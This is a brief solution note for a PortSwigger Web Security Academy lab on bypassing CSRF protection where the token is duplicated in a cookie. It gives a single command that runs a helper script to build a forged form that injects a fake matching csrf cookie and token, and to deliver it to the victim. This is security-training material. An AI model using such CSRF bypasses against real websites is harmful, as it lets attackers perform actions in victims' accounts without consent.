# CSRF where token is duplicated in cookie

https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie

## Exploit

1. `python -m lib.csrf.form <lab-url> <exploit-url> --token-value fake --inject-name csrf --inject-value fake`
2. The exploit is delivered to the victim; the lab is solved.
